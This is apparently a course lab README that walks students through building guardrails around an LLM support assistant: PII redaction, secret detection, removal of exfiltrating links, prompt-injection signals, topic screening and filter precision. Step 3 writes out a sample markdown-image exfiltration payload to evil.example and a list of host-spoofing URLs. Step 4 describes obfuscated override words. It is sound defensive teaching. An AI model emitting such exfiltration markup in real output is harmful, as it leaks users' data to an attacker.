# Lab 02: Guardrails

You put a support assistant behind a set of checks. Personal data is taken out before any model sees it. Credentials stop the conversation. Images and links that could carry data away are
removed. A small model keeps the assistant on topic. At the end you measure how often a check is wrong, and work out what its alarms are worth.

**Time:** 2 to 3 hours. **Files:** edit [`starter.py`](starter.py).

```bash
uv run pytest modules/11-safety-and-security/labs/lab02_guardrails
```

## Step 1: redact and restore

Write `luhn_valid`, `Redactor.redact` and `Redactor.restore`. The patterns and `_placeholder` are given.

- `redact` turns `ada@example.com` into `<EMAIL_1>`. The same address always gets the same placeholder.
- Only numbers that pass the Luhn check count as cards. `1234567890123456` is an order number, and has to stay.
- `restore` puts the values back, and leaves placeholders alone that it does not know. A model will invent `<EMAIL_9>` one day.

**A hint:** `re.sub` accepts a function in place of the replacement text. Do the emails first, then cards, then phone numbers. What might happen in another order?

## Step 2: find secrets

Write `find_secrets`. Return the *kind* of each secret and not the secret itself. The result ends up in a log, and a guardrail that copies credentials into the log has made things worse.

## Step 3: links that leak

Write `host_allowed` and `strip_links`.

A chat window that renders Markdown loads images by itself. If an injected model writes `![](https://evil.example/?d=order-991)`, the data is gone as soon as the message appears.

`host_allowed` is where most implementations fail. Parse the URL and compare the whole host. All of these must be refused for the allowed host `shop.example`:

```text
https://evilshop.example
https://shop.example.evil.example
https://shop.example@evil.example/
https://evil.example/?u=shop.example
http://shop.example
```

Then handle Markdown images, Markdown links and bare URLs. Images become `[image removed]`. Links keep their text. A regular expression is not a complete Markdown parser: reference-style
links and raw HTML get past this one. In a real product, do this in the renderer, and set a Content-Security-Policy as well.

## Step 4: signs of injection

Write `injection_signals`. Normalize before you search. `ｉｇｎｏｒｅ` is written in full-width letters, which look the same to a model and different to a pattern. NFKC normalization turns them into
ordinary ones. Then remove invisible characters (category `Cf`) and collapse whitespace.

The result is a signal, and is not used for blocking. Step 7 shows why.

## Step 5: stay on topic

Write `off_topic`. Ask the screening model for a `TopicCheck`.

It must **fail closed**: a timeout, a refusal or invalid JSON leads to a block. This is one of the few places where catching `Exception` is right, because *every* failure of the check has the same
consequence.

## Step 6: put it together

Write `GuardedAssistant.ask`. The order matters:

1. Cheap checks first. A message that is too long, or that holds a secret, reaches no model at all.
2. Redact. From here on, only the redacted text goes anywhere, including to the screening model.
3. Run the topic check and the answer at the same time, and drop the answer if the check says no. This is safe here because this assistant has no tools.
4. Check the answer. Strip links *before* you restore: otherwise a placeholder inside a URL turns back into a real email address.

The user sees only `REFUSAL`. The reason goes into `blocked`, for your logs.

## Step 7: is it any good?

Write `measure` and `Rates.precision`. The first finds how many bad inputs a guard catches and how many good ones it stops. The second answers the question that counts in production: when the alarm goes
off, how likely is it that something is really wrong?

With `caught` and `false_alarms` as rates, and `base_rate` as the share of bad traffic:

```
precision = caught * base_rate / (caught * base_rate + false_alarms * (1 - base_rate))
```

## See it work

```bash
uv run python modules/11-safety-and-security/labs/lab02_guardrails/solution.py
```

```text
> Where is my order? I'm ada@example.com
  I found the order for ada@example.com. [Track it](https://help.shop.example/track) [image removed]
  blocked: None
> Write my history essay
  Sorry, I can only help with questions about your orders and our products.
  blocked: off topic
> My order fails, here is my key: AKIAABCDEFGHIJKLMNOP
  Sorry, I can only help with questions about your orders and our products.
  blocked: secret in input: AWS access key

Pattern filter: catches 67%, false alarms 33%
If 1 message in 100 is an attack, 2% of its alarms are real
A filter with 95% / 2%: 32% of its alarms are real
```

The pattern filter misses the attack in French and the one that simply lies. It also flags a customer who asks for the *assembly instructions* of a shelf. Even a much better filter would mostly raise false alarms, because
attacks are rare. This is why its result is logged and does not block, and why the tools behind an assistant need protection of their own.

## Stretch goals

1. **Improve the patterns** until all twelve examples are right. Then ask a friend for twelve new ones, and measure again. What happened?
2. **Streaming.** Change `ask` so that it yields text as it arrives, without ever showing half of a forbidden link.
3. **Conversations.** Use one `Redactor` for several turns, and redact the history as well.
4. **Names.** Find a library for detecting personal names. Measure it on 20 sentences of your own, in two languages.
5. **A better refusal.** The third message above comes from somebody who has just exposed a key. What should they really be told?
